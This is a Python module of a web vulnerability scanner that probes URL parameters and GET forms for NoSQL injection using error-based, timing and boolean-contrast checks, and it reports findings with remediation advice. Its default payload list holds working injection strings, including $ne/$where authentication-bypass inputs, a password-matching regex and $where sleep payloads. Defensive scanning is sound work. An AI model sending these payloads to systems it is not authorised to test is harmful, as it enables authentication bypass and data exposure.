"""
nosqli_scanner.py — NoSQL injection scanner (OWASP A03:2021 — Injection).

Phase 12 (docs/AGENTIC_DESIGN.md §M.1). Detection only — no document is read,
changed or extracted. Three deterministic probes (§M.0 — no model call):

* **error-based** — operator payloads (``$ne``, ``$gt``, ``$regex``, ``$where``,
  ``$exists``, ``$in``) in the query value and as bracket-style operator
  parameters (``<param>[$ne]=``); a finding needs a frozen DB error signature
  (MongoDB / CouchDB / Firestore) that is absent from the harmless baseline and
  is not part of the payload (a generic 500 without a DB signature never
  matches);
* **time-based** — ``$where`` sleep payloads measured like the SQLi / CMDi
  timing probes: harmless baseline, the payload, one repeat and one fast
  control; the delay is taken from the response ``elapsed`` values (never
  wall-clock) and the finding carries ``measured_delay_seconds`` /
  ``delay_threshold_seconds``;
* **boolean-based** — a controlled contrast: the ``$ne`` payload must move the
  response away from the harmless baseline (body-length delta >= the
  false-positive threshold) while the ``$eq`` control stays at the baseline.

GET-only: POST / JSON request bodies are deferred (§M.0).
"""
from __future__ import annotations

import time
from typing import Any, Callable, Dict, List, Optional, Tuple
from urllib.parse import parse_qs, urlparse

import requests

from .scanner_base import ScannerBase, fill_form, injectable_inputs

#: Frozen DB error signatures (§M.1) — ``(engine, marker)``. Case-sensitive
#: substrings that only a NoSQL server emits.
ERROR_MARKERS: Tuple[Tuple[str, str], ...] = (
    ("mongodb", "MongoError"),
    ("mongodb", "BSON"),
    ("mongodb", "Cast to ObjectId"),
    ("mongodb", "cannot cast"),
    ("mongodb", "unexpected token"),
    ("couchdb", "compilation_error"),
    ("couchdb", "query_parse_error"),
    ("firestore", "INVALID_ARGUMENT"),
    ("firestore", "failed_precondition"),
)

#: Bracket-style operator parameters sent for URL parameters: ``<param>[$op]=v``.
OPERATOR_PROBES: Tuple[Tuple[str, str], ...] = (
    ("$ne", ""),
    ("$gt", ""),
    ("$regex", ".*"),
    ("$where", "1==1"),
    ("$exists", "true"),
    ("$in", "x"),
)

#: The two operator payloads of the boolean contrast (``$ne`` vs the ``$eq`` control).
TRUE_CONTRAST = '{"$ne": "__awptf_probe__"}'
FALSE_CONTRAST = '{"$eq": "__awptf_probe__"}'

#: Payload list used when no payload file is passed (main.py passes data/nosqli.txt).
DEFAULT_PAYLOADS: Tuple[str, ...] = (
    "' || 1==1 || '",
    "' || $ne: '' || '",
    '{"$ne": ""}',
    '{"$gt": ""}',
    '{"$regex": "^.*"}',
    '{"$where": "1==1"}',
    '{"$exists": true}',
    '{"$in": ["x"]}',
    "'; return true; var x='",
    "' || this.password.match(/.*/)//",
    "' || sleep(5000) || '",
    "' || sleep(5000) || 'x'=='y",
    '{"$where": "sleep(5000)||true"}',
    "'; sleep(5000); var x='",
)

#: Claim prefix the deterministic evidence lines carry.
CLAIM_PREFIX = "nosqli:"

#: Bounds per parameter (§M.1).
MAX_PAYLOADS = 30
MAX_TIME_PAYLOADS = 3
TIME_THRESHOLD = 4.0
MIN_BODY_DELTA = 50


def is_time_payload(payload: str) -> bool:
    """True when the payload carries a ``sleep(...)`` call (routed to the timing path)."""
    return "sleep(" in str(payload or "").lower().replace(" ", "")


def match_error_marker(body: str, baseline: Optional[str] = None,
                       payload: Optional[str] = None) -> Optional[Tuple[str, str]]:
    """The first frozen DB error ``(engine, marker)`` found in *body*, or ``None``.

    The marker must be absent from the harmless *baseline* and must not be part
    of the *payload* (a reflected payload can never be a server error).
    """
    if not body:
        return None
    for engine, marker in ERROR_MARKERS:
        if marker not in body:
            continue
        if baseline is not None and marker in baseline:
            continue
        if payload is not None and marker in payload:
            continue
        return engine, marker
    return None


class NosqliScanner(ScannerBase):
    """OWASP A03:2021 — NoSQL injection (error-based, time-based, boolean contrast)."""

    name = "nosqli"
    owasp_id = "A03:2021"
    description = ("NoSQL injection probes — operator payloads ($ne/$gt/$regex/$where/"
                   "$exists/$in), $where timing probes and a $ne/$eq boolean contrast "
                   "over URL parameters and GET forms")
    TIME_THRESHOLD = TIME_THRESHOLD
    MIN_BODY_DELTA = MIN_BODY_DELTA
    MAX_PAYLOADS = MAX_PAYLOADS
    MAX_TIME_PAYLOADS = MAX_TIME_PAYLOADS
    ERROR_MARKERS = ERROR_MARKERS

    def __init__(self, *args: Any, **kwargs: Any) -> None:
        super().__init__(*args, **kwargs)
        self._emitted: set = set()

    # ── entry points ─────────────────────────────────────────────────────────

    def scan(self) -> List[dict]:
        """Test the query parameters of the target URL itself (agentic entry point)."""
        self.scan_url_params(self._url_params_of(self.target))
        return self.findings

    def scan_forms(self, forms: List[dict]) -> List[dict]:
        """Test GET forms only — a POST form is never submitted (§M.0)."""
        for form in forms or []:
            if str(form.get("method") or "GET").upper() == "POST":
                continue
            action = str(form.get("action") or "")
            inputs = [i for i in form.get("inputs", []) if i.get("name")]
            targets = injectable_inputs(inputs)
            if not action or not targets:
                continue
            param = ",".join(str(i["name"]) for i in targets)
            if (action, param) in self._emitted:
                continue
            self._probe(action, param, True,
                        lambda v, a=action, ins=inputs: self.session.get(
                            a, params=fill_form(ins, v), timeout=self.timeout),
                        None)
        return self.findings

    def scan_url_params(self, url_params: List[dict]) -> List[dict]:
        """Test URL query parameters for NoSQL injection."""
        for param_info in url_params or []:
            url = str(param_info.get("url") or "")
            param = str(param_info.get("param_name") or "")
            if not url or not param or (url, param) in self._emitted:
                continue
            parsed = urlparse(url)
            base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
            query = {k: v[0] for k, v in
                     parse_qs(parsed.query, keep_blank_values=True).items()}

            def send(value: str, b: str = base, q: Dict[str, str] = query,
                     name: str = param) -> Any:
                merged = dict(q)
                merged[name] = value
                return self.session.get(b, params=merged, timeout=self.timeout)

            def send_op(op: str, value: str, b: str = base, q: Dict[str, str] = query,
                        name: str = param) -> Any:
                merged = {k: v for k, v in q.items() if k != name}
                merged[f"{name}[{op}]"] = value
                return self.session.get(b, params=merged, timeout=self.timeout)

            self._probe(url, param, False, send, send_op)
        return self.findings

    # ── internals ────────────────────────────────────────────────────────────

    @property
    def _payloads(self) -> List[str]:
        """Non-timing value payloads (file/``-w`` list or the defaults)."""
        pool = list(self.custom_payloads) if self.custom_payloads else list(DEFAULT_PAYLOADS)
        return [p for p in pool if isinstance(p, str) and p.strip()
                and not is_time_payload(p)][: self.MAX_PAYLOADS]

    @property
    def _time_payloads(self) -> List[str]:
        """Bounded timing payloads (the ``$where`` sleep rows)."""
        pool = list(self.custom_payloads) if self.custom_payloads else list(DEFAULT_PAYLOADS)
        timing = [p for p in pool if isinstance(p, str) and p.strip() and is_time_payload(p)]
        return timing[: self.MAX_TIME_PAYLOADS]

    @staticmethod
    def _url_params_of(url: str) -> List[dict]:
        """``[{"url": url, "param_name": name}]`` for the URL's own query parameters."""
        try:
            query = urlparse(url).query
        except ValueError:
            return []
        return [{"url": url, "param_name": name}
                for name in dict.fromkeys(parse_qs(query, keep_blank_values=True)) if name]

    def _min_body_delta(self) -> int:
        """Body-length delta threshold (``false_positive.min_body_diff_bytes``)."""
        try:
            from utils.config import load_config
            return max(1, int(load_config().get("false_positive.min_body_diff_bytes",
                                                self.MIN_BODY_DELTA)))
        except Exception:  # noqa: BLE001 - config is optional
            return self.MIN_BODY_DELTA

    def _send_timed(self, send: Callable[[str], Any],
                    value: str) -> Tuple[Any, float, bool]:
        """``(response, elapsed_seconds, timed_out)`` from the response's own elapsed value."""
        self._pause()
        start = time.monotonic()
        try:
            resp = send(value)
        except requests.Timeout:
            return None, time.monotonic() - start, True
        except requests.RequestException:
            return None, 0.0, False
        return resp, sum((r.elapsed.total_seconds() for r in [*resp.history, resp]), 0.0), False

    def _probe(self, url: str, param: str, form: bool,
               send: Callable[[str], Any],
               send_op: Optional[Callable[[str, str], Any]]) -> None:
        """Run the error-based, time-based and boolean-contrast probes for one parameter."""
        if (url, param) in self._emitted:
            return
        base_resp, base_elapsed, base_timeout = self._send_timed(send, "1")
        if base_timeout:
            return                            # slow host: a timeout proves nothing
        baseline = (base_resp.text or "") if base_resp is not None else None

        # ── error-based (§M.1) ──────────────────────────────────────────────
        error_probes: List[Tuple[str, Callable[[], Any]]] = []
        if send_op is not None:
            for op, value in OPERATOR_PROBES:
                error_probes.append((f"{param}[{op}]={value}",
                                     lambda o=op, v=value: send_op(o, v)))
        for value_payload in self._payloads:
            error_probes.append((value_payload, lambda p=value_payload: send(p)))
        for payload, fetch in error_probes:
            resp, _, timed_out = self._send_timed(lambda _v, f=fetch: f(), "")
            if resp is None or timed_out:
                continue
            body = resp.text or ""
            if baseline is not None and body == baseline:
                continue
            matched = match_error_marker(body, baseline, payload)
            if matched is None:
                continue
            self._emitted.add((url, param))
            self.findings.append(self.attach_response_context(
                self._error_finding(matched, url=url, param=param, payload=payload,
                                    form=form), resp, payload))
            return

        # ── time-based (§M.1 — baseline, payload, repeat, control) ──────────
        for payload in self._time_payloads:
            resp, elapsed, _ = self._send_timed(send, payload)
            body = (resp.text or "") if resp is not None else ""
            if payload in body:
                continue                      # a reflection is not a time-based finding
            if elapsed - base_elapsed < self.TIME_THRESHOLD:
                continue
            again_resp, again, _ = self._send_timed(send, payload)
            if payload in ((again_resp.text or "") if again_resp is not None else ""):
                continue
            _, control, control_timeout = self._send_timed(send, "hello")
            if (again - base_elapsed < self.TIME_THRESHOLD or control_timeout
                    or control - base_elapsed >= self.TIME_THRESHOLD):
                continue                      # the delay must repeat; the control must stay fast
            measured = min(elapsed, again) - max(base_elapsed, control)
            if measured < self.TIME_THRESHOLD:
                continue
            self._emitted.add((url, param))
            self.findings.append(self.attach_response_context(
                self._time_finding(url=url, param=param, payload=payload, measured=measured,
                                   baseline=base_elapsed, form=form), resp, payload))
            return

        # ── boolean contrast (§M.1 — $ne payload vs the $eq control) ────────
        if baseline is None:
            return
        true_resp, _, true_timeout = self._send_timed(send, TRUE_CONTRAST)
        false_resp, _, false_timeout = self._send_timed(send, FALSE_CONTRAST)
        if true_timeout or false_timeout or true_resp is None or false_resp is None:
            return
        if int(getattr(true_resp, "status_code", 500) or 500) >= 400:
            return
        if int(getattr(false_resp, "status_code", 500) or 500) >= 400:
            return
        true_body = true_resp.text or ""
        false_body = false_resp.text or ""
        if TRUE_CONTRAST in true_body or FALSE_CONTRAST in false_body:
            return                            # reflection is not a contrast
        threshold = self._min_body_delta()
        delta_true = abs(len(true_body) - len(baseline))
        delta_contrast = abs(len(true_body) - len(false_body))
        delta_control = abs(len(false_body) - len(baseline))
        if delta_true < threshold or delta_contrast < threshold or delta_control >= threshold:
            return
        self._emitted.add((url, param))
        self.findings.append(self.attach_response_context(
            self._boolean_finding(url=url, param=param, form=form,
                                  delta=delta_contrast, threshold=threshold),
            true_resp, TRUE_CONTRAST))

    def _error_finding(self, matched: Tuple[str, str], *, url: str, param: str,
                       payload: str, form: bool = False) -> dict:
        """Error-based finding (evidence carries the frozen DB marker)."""
        engine, marker = matched
        where = "GET form" if form else f"URL parameter '{param}'"
        finding = self._finding(
            title=f"NoSQL Injection via {where}",
            severity="HIGH",
            description=(
                f"The response contained the {engine} error signature {marker!r} after the "
                f"NoSQL operator payload {payload!r} was sent to {where}. The application "
                "passes unvalidated input into a NoSQL query, so an attacker can alter the "
                "query logic (authentication bypass or data exposure)."),
            evidence=f"nosqli: {url} param {param} marker {marker}",
            recommendation=(
                "Never pass request values (or objects) straight into a query. Cast and "
                "validate types (e.g. an ObjectId) and reject query-operator keys like "
                "$ne/$gt/$where in user input."),
            owasp_id=self.owasp_id, url=url, cwe_id="CWE-943", parameter=param,
            payload=payload,
        )
        finding["type"] = "NoSQL Injection"
        finding["module"] = self.name
        finding["db_engine"] = engine
        return finding

    def _time_finding(self, *, url: str, param: str, payload: str, measured: float,
                      baseline: float, form: bool = False) -> dict:
        """Time-based finding — carries the delay fields for the gate."""
        where = "GET form" if form else f"URL parameter '{param}'"
        finding = self._finding(
            title=f"NoSQL Injection (Time-Based) via {where}",
            severity="HIGH",
            description=(
                f"The response took {measured:.1f}s longer than the {baseline:.1f}s baseline "
                f"after the NoSQL timing payload {payload!r} was sent to {where}; the delay "
                "repeated and a harmless value stayed fast. This indicates blind NoSQL "
                "injection."),
            evidence=f"nosqli: {url} param {param} time {payload} delay {measured:.2f}",
            recommendation=(
                "Never pass request values into a NoSQL query or a server-side JavaScript "
                "predicate; cast types and disable $where where possible."),
            owasp_id=self.owasp_id, url=url, cwe_id="CWE-943", parameter=param,
            payload=payload,
        )
        finding["type"] = "NoSQL Injection"
        finding["module"] = self.name
        finding["verification_status"] = "suspected"
        finding["verification_reason"] = (
            f"Delay of {measured:.1f}s over the {baseline:.1f}s baseline, measured by the "
            "nosqli module from the response elapsed values; no document data was read")
        finding["measured_delay_seconds"] = round(float(measured), 3)
        finding["delay_threshold_seconds"] = float(self.TIME_THRESHOLD)
        return finding

    def _boolean_finding(self, *, url: str, param: str, form: bool = False,
                         delta: int = 0, threshold: int = 0) -> dict:
        """Boolean-contrast finding — carries the contrast fields for the gate (§M.5)."""
        where = "GET form" if form else f"URL parameter '{param}'"
        finding = self._finding(
            title=f"NoSQL Injection (Boolean-Based) via {where}",
            severity="MEDIUM",
            description=(
                f"The operator payload {TRUE_CONTRAST!r} changed the response compared with "
                f"the harmless baseline, while the control payload {FALSE_CONTRAST!r} matched "
                f"the baseline. That controlled contrast indicates the value reaches a NoSQL "
                f"query as an operator object ({where})."),
            evidence=(f"nosqli: {url} param {param} boolean contrast "
                      f"{TRUE_CONTRAST} {FALSE_CONTRAST}"),
            recommendation=(
                "Never pass request values straight into a NoSQL query. Cast and validate "
                "types and reject query-operator keys ($ne/$eq/$gt) in user input."),
            owasp_id=self.owasp_id, url=url, cwe_id="CWE-943", parameter=param,
            payload=TRUE_CONTRAST,
        )
        finding["type"] = "NoSQL Injection"
        finding["module"] = self.name
        finding["verification_status"] = "suspected"
        finding["contrast_delta_bytes"] = int(delta)
        finding["contrast_threshold_bytes"] = int(threshold)
        return finding
